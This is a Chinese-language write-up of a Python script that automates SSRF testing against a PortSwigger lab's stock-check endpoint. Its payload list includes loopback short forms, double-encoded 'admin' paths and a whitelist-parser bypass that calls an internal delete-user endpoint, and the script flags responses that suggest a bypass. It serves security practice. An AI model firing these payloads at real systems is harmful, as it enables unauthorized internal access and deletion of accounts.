# Python 自动化：SSRF 漏洞批量检测与绕过脚本

## 🎯 1. 脚本目的
在手工通过 Burp Suite 验证了 PortSwigger 白名单 SSRF 靶场后，为了提升真实安服场景下的测试效率，将手工验证过程转化为 Python 自动化脚本。实现对目标 URL 的 SSRF Payload 批量发送与自动化特征判定。

## 🛠️ 2. 环境与依赖
- **语言**: Python 3.x
- **核心库**: `requests` (处理 HTTP 请求), `urllib3` (忽略 SSL 警告)
- **工具**: PyCharm

## 💻 3. 核心代码骨架
> 代码遵循“通用引擎 + 专属特征”的设计思路，只修改 Payload 字典和判断逻辑，即可复用于其他漏洞测试。

```python
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 1. 目标环境配置 (替换为实际抓包的数据)
target_url = "https://YOUR-LAB-ID.web-security-academy.net/product/stock"
cookie_value = "YOUR_SESSION_COOKIE"

headers = {
    "Cookie": f"session={cookie_value}",
    "Content-Type": "application/x-www-form-urlencoded"
}

# 2. Payload 武器库 (黑名单及白名单绕过特征)
payloads = [
    "http://127.0.0.1/",                                                            # 预期：被拦截
    "http://127.1/",                                                                # 预期：绕过短格式
    "http://127.1/%2561dmin/delete?username=carlos",                                # 预期：绕过路径关键字
    "http://127.0.0.1%2523@stock.weliketoshop.net/%2561dmin/delete?username=carlos" # 预期：绕过白名单解析
]

print("[*] 开始执行 SSRF 自动化验证脚本...\n")

# 3. 批量请求与自动化判定
for payload in payloads:
    data = {"stockApi": payload}
    
    try:
        # 发送请求，关闭证书校验，设置超时
        response = requests.post(target_url, headers=headers, data=data, verify=False, timeout=10)
        
        print(f"[*] 正在测试 Payload: {payload}")
        print(f"    -> 状态码: {response.status_code} | 响应长度: {len(response.text)}")
        
        # 核心判断逻辑：排除 WAF 黑名单特征，且状态码为 200/302/500 视为高概率绕过成功
        if response.status_code in [200, 302, 500] and "External stock check host must be" not in response.text:
            print("    -> [!!!] 警告：可能存在漏洞或绕过成功！")
        else:
            print("    -> 拦截或失败。")
            
        print("-" * 60)
        
    except Exception as e:
        print(f"[!] 请求发生异常: {e}")
        print("-" * 60)
效果显示：
<img width="1888" height="777" alt="image" src="https://github.com/user-attachments/assets/f1fcdda7-6ce8-43e5-a48f-7ec029d35524" />

